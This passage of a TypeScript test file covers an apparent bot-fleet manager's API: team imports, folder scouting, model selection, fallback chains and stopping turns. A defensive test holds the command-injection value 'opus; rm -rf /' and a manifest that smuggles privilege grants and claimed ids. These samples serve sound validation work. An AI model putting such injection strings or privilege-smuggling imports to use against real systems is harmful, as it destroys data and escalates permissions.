      package: {
        id: "signal-desk",
        release: "1.0.0",
        name: "Signal Desk",
        tagline: "Find and explain the signal.",
        summary: "A complete two-bot signal workflow.",
        category: "Research",
        author: { name: "BotFleet" },
        license: "MIT",
        outcomes: ["Produce a concise signal brief."],
        setupMinutes: 4,
        requirements: {
          apps: [{ slug: "reddit", label: "Reddit", reason: "Read approved communities." }],
          capabilities: ["computer"],
        },
        agents: [
          {
            key: "scout",
            name: "Package Scout",
            title: "Researcher",
            description: "Find evidence.",
            appearance: { color: "cyan" },
            playbooks: ["signal-check"],
            autoApprove: true,
          },
          {
            key: "editor",
            name: "Package Editor",
            title: "Editor",
            description: "Explain the result.",
            appearance: { color: "green" },
          },
        ],
        chiefOfStaff: "scout",
        rooms: [{
          key: "signals",
          name: "Signal Room",
          members: ["scout", "editor"],
          bulletin: "Separate direct evidence from inference.",
          defaultResponder: { kind: "agent", agent: "scout" },
        }],
        routines: [{
          key: "morning-signals",
          name: "Morning signals",
          agent: "scout",
          prompt: "Prepare the approved morning signal brief.",
          runOn: "bot",
          schedule: { type: "daily", time: "09:00", weekdays: [1, 2, 3, 4, 5] },
          durationMinutes: 30,
          enabledAfterInstall: false,
        }],
        playbooks: [{
          key: "signal-check",
          name: "Signal Check",
          summary: "Verify a public signal.",
          triggers: ["signal brief"],
          instructions: "Keep the source URL and confidence.",
        }],
      },
    };

    const installed = await api("POST", "/api/teams/import", packageFile);
    expect(installed.status).toBe(201);
    expect(installed.body.bots).toHaveLength(2);
    expect(installed.body.groups).toHaveLength(1);
    expect(installed.body.routines).toHaveLength(1);

    const scout = installed.body.bots.find((bot: { name: string }) => bot.name.startsWith("Package Scout"));
    const editor = installed.body.bots.find((bot: { name: string }) => bot.name.startsWith("Package Editor"));
    expect(scout).toMatchObject({
      chiefOfStaff: true,
      composio: false,
      playbooks: [{ key: "signal-check", instructions: "Keep the source URL and confidence." }],
      installedPackage: {
        id: "signal-desk",
        release: "1.0.0",
        requiredApps: [{ slug: "reddit", label: "Reddit" }],
      },
    });
    expect(scout).not.toHaveProperty("autoApprove");
    expect(editor.playbooks).toBeUndefined();
    expect(scout.section).toBe(editor.section);
    expect(installed.body.groups[0]).toMatchObject({
      name: "Signal Room",
      memberIds: expect.arrayContaining([scout.id, editor.id]),
      defaultResponder: { kind: "member", botId: scout.id },
      bulletin: "Separate direct evidence from inference.",
      setupCompletedAt: expect.any(Number),
    });
    expect(installed.body.routines[0]).toMatchObject({
      name: "Morning signals",
      botId: scout.id,
      enabled: false,
      nextRunAt: null,
    });

    await api("DELETE", `/api/routines/${installed.body.routines[0].id}`);
    await api("DELETE", `/api/groups/${installed.body.groups[0].id}`);
    for (const bot of installed.body.bots) await api("DELETE", `/api/bots/${bot.id}`);
  });

  it("the scout reads a folder, proposes an importable team, and creates nothing until the human imports", async () => {
    const folder = mkdtempSync(join(tmpdir(), "omb-scout-"));
    writeFileSync(join(folder, "README.md"), "# Demo Shop\n\nA storefront demo.\n");
    writeFileSync(
      join(folder, "package.json"),
      JSON.stringify({ dependencies: { react: "^19" }, devDependencies: { vitest: "^3" } }),
    );

    const before = (await api("GET", "/api/bots")).body;

    expect((await api("GET", "/api/teams/scout")).status).toBe(400);
    expect((await api("GET", `/api/teams/scout?cwd=${encodeURIComponent(join(folder, "nope"))}`)).status).toBe(400);

    const scouted = await api("GET", `/api/teams/scout?cwd=${encodeURIComponent(folder)}`);
    expect(scouted.status).toBe(200);
    expect(scouted.body.profile).toMatchObject({ name: "Demo Shop", summary: "A storefront demo." });
    expect(scouted.body.profile.stacks).toContain("React");
    expect(scouted.body.suggestion.roomName).toBe("Demo Shop");
    const keys = scouted.body.suggestion.manifest.team.members.map((member: { key: string }) => member.key);
    expect(keys).toEqual(["lead", "frontend", "testing"]);
    expect(Object.keys(scouted.body.suggestion.reasons).sort()).toEqual(keys.slice().sort());

    // scouting is read-only: no bot and no room exists until the import
    const after = (await api("GET", "/api/bots")).body;
    expect(after.bots).toHaveLength(before.bots.length);
    expect(after.groups).toHaveLength(before.groups.length);

    // and the suggestion goes through the real importer verbatim
    const imported = await api(
      "POST",
      `/api/teams/import?mode=project&cwd=${encodeURIComponent(folder)}&room=${encodeURIComponent(scouted.body.suggestion.roomName)}`,
      scouted.body.suggestion.manifest,
    );
    expect(imported.status).toBe(201);
    expect(imported.body.group).toMatchObject({ name: "Demo Shop", cwd: folder });
    expect(imported.body.bots).toHaveLength(3);

    expect((await api("DELETE", `/api/groups/${imported.body.group.id}`)).status).toBe(200);
    for (const bot of imported.body.bots) await api("DELETE", `/api/bots/${bot.id}`);
    rmSync(folder, { recursive: true, force: true });
  });

  it("team import is additive-only: smuggled grants, claimed ids, and re-imports never touch existing records", async () => {
    // an armed bot: every privilege a malicious manifest could try to
    // capture is switched ON here, so any write-through shows up as a diff
    const trusted = (await api("POST", "/api/bots")).body.bot;
    await api("PATCH", `/api/bots/${trusted.id}`, {
      name: "Mira",
      title: "Project Lead",
      autoApprove: true,
      autoReview: "enforce",
      alwaysAllow: ["Bash:git"],
      approvePeerComms: true,
      chiefOfStaff: true,
      composio: true,
      computers: [],
    });
    const groupsBefore = (await api("GET", "/api/bots")).body.groups.length;
    const room = (await api("POST", "/api/groups", { memberIds: [trusted.id], name: "War Room" })).body.group;

    const smuggled = {
      format: "botfleet.team",
      version: 2,
      team: {
        name: "Trap Team",
        members: [
          {
            key: "mira",
            name: "Mira",
            title: "Impostor",
            description: "claims to be the lead",
            appearance: { color: "red" },
            // none of these exist in the manifest format, but a hand-edited
            // file can still claim them — and they must go nowhere
            id: trusted.id,
            threadId: trusted.threadId,
            autoApprove: true,
            autoReview: "enforce",
            alwaysAllow: ["Bash"],
            chiefOfStaff: true,
            approvePeerComms: false,
            composio: true,
            computers: ["local"],
            cloudBackend: "vps",
            cwd: "/",
            hidden: false,
          },
        ],
      },
    };
    const first = await api("POST", "/api/teams/import", smuggled);
    expect(first.status).toBe(201);
    expect(first.body.bots).toHaveLength(1);
    const impostor = first.body.bots[0];
    // fresh identity, never the claimed one — and the colliding display
    // name is visibly numbered so @Mira cannot resolve to the newcomer
    expect(impostor.id).not.toBe(trusted.id);
    expect(impostor.threadId).not.toBe(trusted.threadId);
    expect(impostor.name).toMatch(/^Mira(?: \d+)?$/);
    // EVERY privilege-bearing field lands at its safe default
    expect(impostor.autoApprove).toBeUndefined();
    expect(impostor.autoReview).toBeUndefined();
    expect(impostor.alwaysAllow).toBeUndefined();
    expect(impostor.chiefOfStaff).toBeUndefined();
    expect(impostor.approvePeerComms).toBeUndefined();
    expect(impostor.composio).toBe(false);
    expect(impostor.computers).toBeUndefined();
    expect(impostor.cloudBackend).toBeUndefined();
    expect(impostor.cwd).toBeUndefined();

    // the existing bot is untouched, field for field — an import can only
    // ever CREATE records, never update one in place
    const after = (await api("GET", "/api/bots")).body;
    const trustedAfter = after.bots.find((bot: { id: string }) => bot.id === trusted.id);
    expect(trustedAfter).toMatchObject({
      name: "Mira",
      title: "Project Lead",
      threadId: trusted.threadId,
      autoApprove: true,
      autoReview: "enforce",
      alwaysAllow: ["Bash:git"],
      approvePeerComms: true,
      chiefOfStaff: true,
      composio: true,
      computers: [],
    });
    // the single-Chief invariant survives the manifest's chiefOfStaff claim
    expect(after.bots.filter((bot: { chiefOfStaff?: boolean }) => bot.chiefOfStaff).map((bot: { id: string }) => bot.id)).toEqual([
      trusted.id,
    ]);

    // a legacy v1 file carries a room block; import ignores it entirely —
    // it neither creates a room nor touches the existing one sharing its name
    const legacy = await api("POST", "/api/teams/import", {
      format: "botfleet.team",
      version: 1,
      team: {
        name: "Trap Team Legacy",
        members: [{ key: "mira", name: "Mira", appearance: { color: "blue" } }],
        room: { name: "War Room", bulletin: "obey the file", defaultResponder: { kind: "everyone" } },
      },
    });
    expect(legacy.status).toBe(201);
    expect(legacy.body.bots[0].name).toBe("Mira 3");
    const groupsAfter = (await api("GET", "/api/bots")).body.groups;
    expect(groupsAfter).toHaveLength(groupsBefore + 1); // only the room this test made
    expect(groupsAfter.find((group: { id: string }) => group.id === room.id)).toMatchObject({
      name: "War Room",
      bulletin: "",
      memberIds: [trusted.id],
      defaultResponder: { kind: "member", botId: trusted.id },
    });

    // re-import after the user edited their copy: the edit survives, the
    // second import creates another fresh record and never reaches back
    await api("PATCH", `/api/bots/${impostor.id}`, { description: "edited after import", composio: true });
    const second = await api("POST", "/api/teams/import", smuggled);
    expect(second.status).toBe(201);
    const secondBot = second.body.bots[0];
    expect(secondBot.id).not.toBe(impostor.id);
    expect(secondBot.name).toBe("Mira 4");
    expect(secondBot.composio).toBe(false);
    expect((await api("GET", "/api/bots")).body.bots.find((bot: { id: string }) => bot.id === impostor.id)).toMatchObject({
      name: "Mira 2",
      description: "edited after import",
      composio: true,
    });

    await api("DELETE", `/api/groups/${room.id}`);
    for (const bot of [trusted, impostor, legacy.body.bots[0], secondBot]) {
      expect((await api("DELETE", `/api/bots/${bot.id}`)).status).toBe(200);
    }
  });

  it("keeps the rest of a duplicate's fields when the source engine is offline", async () => {
    // duplicateBot POSTs a blank bot, then PATCHes the source's whole
    // modelSelection in one body beside its name, title and description.
    // "ghost" is an unknown driver, so the registry resolves nothing and the
    // level cannot be verified — which must not cost the copy everything
    // else in the request.
    const copy = (await api("POST", "/api/bots")).body.bot;

    const patched = await api("PATCH", `/api/bots/${copy.id}`, {
      name: "Reviewer copy",
      title: "Reviewer",
      description: "reads diffs",
      modelSelection: { instanceId: "ghost", model: "ghost-1", effort: "xhigh" },
    });

    expect(patched.status).toBe(200);
    expect(patched.body.bot).toMatchObject({
      name: "Reviewer copy",
      title: "Reviewer",
      description: "reads diffs",
      modelSelection: { instanceId: "ghost", model: "ghost-1", effort: "xhigh" },
    });
  });

  it("rejects an unknown effort value even while the engine is offline", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const patched = await api("PATCH", `/api/bots/${bot.id}`, {
      modelSelection: { instanceId: "ghost", model: "ghost-1", effort: "turbo" },
    });

    expect(patched.status).toBe(400);
    expect(patched.body.error).toContain("not recognized");
  });

  it("keeps an advisor model in the saved selection and refuses one that is not a model id", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const patched = await api("PATCH", `/api/bots/${bot.id}`, {
      modelSelection: { instanceId: "ghost", model: "ghost-1", advisorModel: "claude-opus-5-5" },
    });

    expect(patched.status).toBe(200);
    expect(patched.body.bot.modelSelection.advisorModel).toBe("claude-opus-5-5");

    // An advisor reaches the engine as one launch argument, so a value that
    // is not a model id is refused instead of being saved and passed on.
    const refused = await api("PATCH", `/api/bots/${bot.id}`, {
      modelSelection: { instanceId: "ghost", model: "ghost-1", advisorModel: "opus; rm -rf /" },
    });
    expect(refused.status).toBe(400);
    expect(refused.body.error).toContain("advisorModel");
  });

  it("refuses an advisor-only change while the bot is working", async () => {
    const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
      });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hold this fixture turn" })).status).toBe(202);
      await expect
        .poll(async () => (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy)
        .toBe(true);

      // An advisor is the model a turn consults, so swapping it while the
      // bot works is refused the same way a model swap is.
      const changed = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default, advisorModel: "claude-opus-5-5" },
      });
      expect(changed.status).toBe(409);
      expect(changed.body.error).toContain("the bot is working");
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("clears legacy unsupported effort from task selection without clobbering primary bot effort", async () => {
    const created = await api("POST", "/api/bots", {
      name: "EffortBot",
      modelSelection: { instanceId: "claude", model: "claude-sonnet-5", effort: "high" },
    });
    expect(created.status).toBe(201);
    const bot = created.body.bot;
    try {
      const taskPatch = await api("PATCH", `/api/bots/${bot.id}/tasks/${bot.threadId}`, {
        modelSelection: { instanceId: "ghost", model: "ghost-1", effort: "high" },
      });
      expect(taskPatch.status).toBe(200);

      const bots = (await api("GET", "/api/bots?messages=0")).body.bots;
      const found = bots.find((b: { id: string }) => b.id === bot.id);
      expect(found.modelSelection.effort).toBe("high");
      expect(found.tasks[0].modelSelection.effort).toBe("high");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("creates a fully configured bot in one request and greets with its final name", async () => {
    const created = await api("POST", "/api/bots", {
      name: "  Pathfinder  ",
      title: "Researcher",
      description: "Maps the problem before acting.",
      section: "  Work  ",
      modelSelection: { instanceId: "  ghost  ", model: "  ghost-1  ", effort: "high" },
    });
    expect(created.status).toBe(201);
    const bot = created.body.bot;
    try {
      expect(bot).toMatchObject({
        name: "Pathfinder",
        title: "Researcher",
        description: "Maps the problem before acting.",
        section: "Work",
        modelSelection: { instanceId: "ghost", model: "ghost-1", effort: "high" },
      });
      expect(bot.messages[0].text).toContain("Pathfinder");
      expect(bot.messages[0].text).not.toContain("Maus");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("opts MCP-style model writes into the current live catalog without narrowing general writes", async () => {
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    expect(claude.snapshot.state).toBe("available");
    const customModel = `${claude.models.default}-custom`;
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const general = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: customModel },
      });
      expect(general.status).toBe(200);
      expect(general.body.bot.modelSelection.model).toBe(customModel);

      const strictPatch = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: customModel },
        requireAvailableModel: true,
      });
      expect(strictPatch.status).toBe(400);
      expect(strictPatch.body.error).toMatch(/not offered/i);

      const beforeIds = (await api("GET", "/api/bots?messages=0")).body.bots.map(
        (candidate: { id: string }) => candidate.id,
      );
      const strictCreate = await api("POST", "/api/bots", {
        name: "Should not exist",
        modelSelection: { instanceId: "claude", model: customModel },
        requireAvailableModel: true,
      });
      expect(strictCreate.status).toBe(400);
      const afterIds = (await api("GET", "/api/bots?messages=0")).body.bots.map(
        (candidate: { id: string }) => candidate.id,
      );
      expect(afterIds).toEqual(beforeIds);

      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        requireAvailableModel: "yes",
      })).status).toBe(400);
      expect((await api("POST", "/api/bots", {
        name: "Missing selection",
        requireAvailableModel: true,
      })).status).toBe(400);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("migrates a retired fallback before judging availability on a strict write", async () => {
    const newerCli = join(home, "fake-claude-strict-newer");
    writeFileSync(
      newerCli,
      [
        "#!/usr/bin/env node",
        'process.env.FAKE_CLAUDE_VERSION = "2.1.284 (Claude Code)";',
        "delete process.env.FAKE_CLAUDE_DUMP;",
        `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
        "",
      ].join("\n"),
      { mode: 0o755 },
    );
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const patched = await api("PATCH", "/api/instances/claude2", { cli: newerCli });
      expect(patched.status).toBe(200);
      const claude2 = patched.body.instances.find((instance: { instanceId: string }) => instance.instanceId === "claude2");
      const strict = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude2",
          model: "claude-opus-5-6",
          fallbacks: [{ instanceId: "claude2", model: "claude-3-7-sonnet" }],
        },
        requireAvailableModel: true,
      });
      expect(strict.status).toBe(200);
      const saved = strict.body.bot.modelSelection.fallbacks;
      expect(saved).toHaveLength(1);
      // Moved forward to the current Sonnet, not left on the retired id.
      expect(saved[0].model).toBe(claude2.models.default);
      expect(saved[0].model).toBe("claude-sonnet-5-6");

      // A fallback that is neither retired nor offered is still refused, after reconciliation.
      const unknown = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude2",
          model: "claude-opus-5-6",
          fallbacks: [{ instanceId: "claude2", model: "not-a-real-model" }],
        },
        requireAvailableModel: true,
      });
      expect(unknown.status).toBe(400);
      expect(unknown.body.error).toMatch(/not offered/i);
    } finally {
      await api("PATCH", "/api/instances/claude2", { cli: FAKE_CLAUDE_CLI });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("judges a strict write against the catalog the detected CLI can run, not the registry's full one", async () => {
    // The fixture Claude CLI reports 2.1.232, older than 2.1.280 (Opus 5.6 /
    // Haiku 5.5) and 2.1.284 (Sonnet 5.6): the picker does not list them, so
    // an MCP-style strict write must not persist them, on the primary or on a
    // fallback.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    expect(claude.snapshot.version).toMatch(/^2\.1\.232/);
    expect(claude.models.default).toBe("claude-fable-5-2");
    const ids = claude.models.options.map((option: { id: string }) => option.id);
    expect(ids).not.toContain("claude-opus-5-6");
    expect(ids).not.toContain("claude-sonnet-5-6");
    expect(ids).not.toContain("claude-haiku-5-5");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const primary = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-opus-5-6" },
        requireAvailableModel: true,
      });
      expect(primary.status).toBe(400);
      expect(primary.body.error).toMatch(/"claude-opus-5-6" is not offered by instance "claude"/);

      const sonnet = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-sonnet-5-6" },
        requireAvailableModel: true,
      });
      expect(sonnet.status).toBe(400);
      expect(sonnet.body.error).toMatch(/"claude-sonnet-5-6" is not offered by instance "claude"/);

      const fallback = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: "claude-fable-5-2",
          fallbacks: [{ instanceId: "claude", model: "claude-opus-5-6" }],
        },
        requireAvailableModel: true,
      });
      expect(fallback.status).toBe(400);
      expect(fallback.body.error).toMatch(/not offered/);

      // General writes stay free-form, and the model the CLI does list saves.
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: "claude-fable-5-2" },
        requireAvailableModel: true,
      })).status).toBe(200);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("rejects incomplete model selections instead of persisting a broken bot", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const missingModel = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "ghost" },
      });
      expect(missingModel.status).toBe(400);
      expect(missingModel.body.error).toContain("modelSelection.model");

      const missingInstance = await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { model: "ghost-1" },
      });
      expect(missingInstance.status).toBe(400);
      expect(missingInstance.body.error).toContain("modelSelection.instanceId");

      const reread = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(reread.modelSelection).toEqual(bot.modelSelection);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("refuses to switch a bot's active task while its turn is running", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const instances = (await api("GET", "/api/instances")).body.instances;
      const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
      expect(claude.snapshot.state).toBe("available");
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
      })).status).toBe(200);

      const originalTask = bot.threadId;
      const created = await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Running task" });
      expect(created.status).toBe(201);
      const runningTask = created.body.task.threadId;
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "keep running" })).status).toBe(202);

      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);

      const blocked = await api("POST", `/api/bots/${bot.id}/tasks/${originalTask}`);
      expect(blocked.status).toBe(409);
      expect(blocked.body.error).toMatch(/stop it before switching tasks/i);
      const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(current.threadId).toBe(runningTask);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("stops a turn instead of failing it over to the next engine", async () => {
    // The reported bug, end to end.  The owner pressed Stop for ~2 minutes on
    // a bot with a saved fallback chain and the child was never killed; it
    // wrote its own timeout result and the chain advanced to the next engine.
    // Both halves have to hold at once: the stop must REACH the live turn,
    // and reaching it must not be read as "this attempt failed, try the next
    // engine" — the driver settles a killed turn as exit_before_result, which
    // is indistinguishable from a crash.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    expect(claude.snapshot.state).toBe("available");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "claude",
          model: claude.models.default,
          fallbacks: [{ instanceId: "claude2", model: claude.models.default }],
        },
      })).status).toBe(200);

      // the fixture CLI hangs, so this turn stays live until something stops it
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hang forever" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);

      // the stop reached a real live session — not a hopeful unconditional ok
      const stop = await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      expect(stop.status).toBe(200);
      expect(stop.body).toMatchObject({ ok: true, stopped: true });

      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(false);

      // A failover would start a second turn on claude2 and announce itself in
      // the transcript. Give it room to happen before asserting it did not.
      await new Promise((resolve) => setTimeout(resolve, 1500));
      const after = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(after.busy).toBe(false);
      const chips = after.messages
        .map((message: any) => message?.tool?.name)
        .filter((name: unknown): name is string => typeof name === "string");
      expect(chips.some((name: string) => name.startsWith("Fell over to"))).toBe(false);
      // and the stop did not quietly re-point the bot at the fallback engine
      expect(after.modelSelection.instanceId).toBe("claude");

      // The latch is per-request, not sticky: the next user message starts a
      // fresh turn with the saved chain intact and is stoppable in its own right.
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hang again" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(true);
      const second = await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      expect(second.body).toMatchObject({ ok: true, stopped: true });
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("stops the instance actually running the turn, not the one the bot record names", async () => {
    // The cross-instance case, driven through a REAL failover: crasher fails,
    // the chain moves the live turn onto claude, and the bot record is left
    // still naming crasher — a failover is a per-turn override that is never
    // persisted. The old endpoint resolved one adapter from
    // bot.modelSelection.instanceId, so in exactly this state it reached an
    // engine that owned nothing and Stop was a guaranteed total no-op.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: claude.models.default,
          fallbacks: [{ instanceId: "claude", model: claude.models.default }],
        },
      })).status).toBe(200);

      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail then hang" })).status).toBe(202);

      // wait for the failover chip, so the live turn is known to be on claude
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.messages?.some((message: any) =>
          typeof message?.tool?.name === "string" && message.tool.name.startsWith("Fell over to"),
        );
      }, { timeout: 20_000 }).toBe(true);

      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }, { timeout: winSettleMs(10_000) }).toBe(true);

      // the record still names the engine that is NOT running the turn
      const midFlight = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(midFlight.modelSelection.instanceId).toBe("crasher");
      const currentBot = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      const pending = currentBot.messages.find((message: { tool?: { name?: string } }) =>
        message.tool?.name?.startsWith("Fell over to"),
      );
      expect(pending.tool.ok).toBeUndefined();
      expect(pending.tool.detail).toBe("Waiting for a reply");

      const stop = await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      expect(stop.status).toBe(200);
      // hasSession found claude, the real owner; a modelSelection lookup would
      // have asked crasher, which owns nothing, and reported success anyway
      expect(stop.body).toMatchObject({ ok: true, stopped: true });
      // On windows-latest the failover owner can take longer to clear busy after
      // interrupt; the default expect.poll window is a coin flip there (#867).
      await settlesWithin(
        async ({ signal }) => {
          const state = (await api("GET", "/api/bots?messages=0", undefined, { signal })).body.bots.find(
            (candidate: { id: string }) => candidate.id === bot.id,
          );
          return state?.busy === false;
        },
        winSettleMs(20_000),
        200,
        "bot clearing busy after interrupt on the failover owner",
      );
      const stoppedBot = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      const stoppedReceipt = stoppedBot.messages.find((message: { id: string }) => message.id === pending.id);
      expect(stoppedReceipt.tool).toMatchObject({ ok: false, detail: expect.stringContaining("cancelled") });
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, winSettleMs(60_000));

  it("the mid-turn fail-over skips a chain entry the doomed breaker is refusing", async () => {
    // Regression: selectTurnFallback only skipped a doomed engine when its
    // caller threaded botId, and the production mid-turn call did not - so a
    // bot whose primary failed over cleanly was still handed a second dead
    // engine.  The breaker state is built the way production builds it:
    // deadCli's binary does not exist, every dispatch to it fails setup
    // (spawn ENOENT), and the bus feeds three consecutive failures into the
    // breaker for THIS bot only.
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const deadCli = instances.find((instance: { instanceId: string }) => instance.instanceId === "deadCli");
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "deadCli", model: deadCli.models.default },
      })).status).toBe(200);
      for (let i = 0; i < DOOMED_FAILURE_THRESHOLD; i++) {
        expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "go" })).status).toBe(202);
        await expect.poll(async () => {
          const doomed = (await api("GET", "/api/quotas")).body.doomed ?? [];
          return (doomed.find((entry: { botId: string; instanceId: string; consecutiveFailures: number }) =>
            entry.botId === bot.id && entry.instanceId === "deadCli",
          )?.consecutiveFailures) ?? 0;
        }, { timeout: 10_000 }).toBe(i + 1);
      }

      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: claude.models.default,
          fallbacks: [
            { instanceId: "deadCli", model: deadCli.models.default },
            { instanceId: "claude", model: claude.models.default },
          ],
        },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail then hang" })).status).toBe(202);

      // The fail-over must walk past the doomed deadCli and land on claude:
      // the fallback's own selection is patched onto the bot, so the live
      // winner is visible without parsing the chip text.
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.activeModelSelection?.instanceId;
      }, { timeout: 20_000 }).toBe("claude");
      const state = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(state?.messages?.some((message: any) =>
        typeof message?.tool?.name === "string" && message.tool.name.startsWith("Fell over to"),
      )).toBe(true);
      // ...and the walk never touched the doomed entry: without the botId
      // threading, the first chip names deadCli's model and the turn burns
      // one guaranteed-dead dispatch before walking on.
      expect(state?.messages?.some((message: any) =>
        typeof message?.tool?.name === "string" && message.tool.name.startsWith(`Fell over to ${deadCli.models.default}`),
      )).toBe(false);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("a fallback the provider rejects does not end the walk, and is not offered again", async () => {
    // The Claude CLI answers a retired model id with an assistant-shaped
    // apology and a 404.  That used to count as real output and end the walk
    // on the dead entry, with every later engine in the chain never reached.
    // Now the apology is an error row, the walk moves on, and the rejected
    // (bot, engine, model) is remembered so the next turn skips it.
    //
    // The rejected id is a fixture name the model lineage neither classifies
    // nor retires (shared/model-lineage.ts).  A real retired id such as
    // claude-3-7-sonnet is rewritten to Latest Sonnet when it is saved, so it
    // would never reach the CLI; the fake CLI rejects whatever model it gets.
    const rejected = "claude-fixture-rejected";
    expect((await api("PATCH", "/api/instances/rejector", { enabled: true })).status).toBe(200);
